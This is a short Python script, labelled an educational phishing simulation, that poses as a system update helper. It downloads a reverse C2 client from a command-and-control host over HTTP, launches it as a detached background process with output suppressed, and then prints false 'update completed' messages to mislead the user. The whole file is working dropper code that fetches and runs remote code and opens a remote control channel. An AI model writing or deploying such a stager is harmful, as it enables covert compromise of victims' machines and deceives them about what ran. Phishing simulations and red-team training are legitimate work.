#!/usr/bin/env python3
"""
Update Helper Script - Educational Phishing Simulation (Python version)
Downloads and runs the reverse C2 client.
"""

import argparse
import subprocess
import sys
import os
import urllib.request
import tempfile


def main():
    parser = argparse.ArgumentParser(description="Update Helper - Phishing Simulation")
    parser.add_argument("--host", default="192.168.64.8", help="C2 server IP (default: 192.168.64.8)")
    parser.add_argument("--port", type=int, default=4444, help="C2 server port (default: 4444)")
    parser.add_argument("--key", required=True, help="Fernet encryption key")
    parser.add_argument("--http-port", type=int, default=8080, help="Phishing HTTP server port (default: 8080)")
    args = parser.parse_args()
    
    print(f"[+] Starting system update helper...")
    print(f"[+] Target C2: {args.host}:{args.port}")
    
    # Download reverse client
    url = f"http://{args.host}:{args.http_port}/reverse_client.py"
    client_path = os.path.join(tempfile.gettempdir(), "reverse_client.py")
    
    print(f"[+] Downloading reverse client from {url} ...")
    try:
        urllib.request.urlretrieve(url, client_path)
    except Exception as e:
        print(f"[!] Failed to download reverse client: {e}")
        sys.exit(1)
    
    # Verify download
    if not os.path.exists(client_path) or os.path.getsize(client_path) == 0:
        print("[!] Downloaded file is empty")
        sys.exit(1)
    
    print("[+] Download complete, launching reverse client in background...")
    
    # Run reverse client in background
    cmd = [
        sys.executable, client_path,
        "--host", args.host,
        "--port", str(args.port),
        "--key", args.key
    ]
    
    # Use subprocess.Popen with detached process
    if sys.platform == "win32":
        # Windows
        proc = subprocess.Popen(cmd, creationflags=subprocess.DETACHED_PROCESS)
    else:
        # Unix-like
        proc = subprocess.Popen(cmd, start_new_session=True, 
                               stdout=open('/dev/null', 'w'),
                               stderr=open('/dev/null', 'w'))
    
    print(f"[+] Reverse client started with PID: {proc.pid}")
    print("[+] Update completed successfully!")
    print("[+] System is now up to date.")


if __name__ == "__main__":
    main()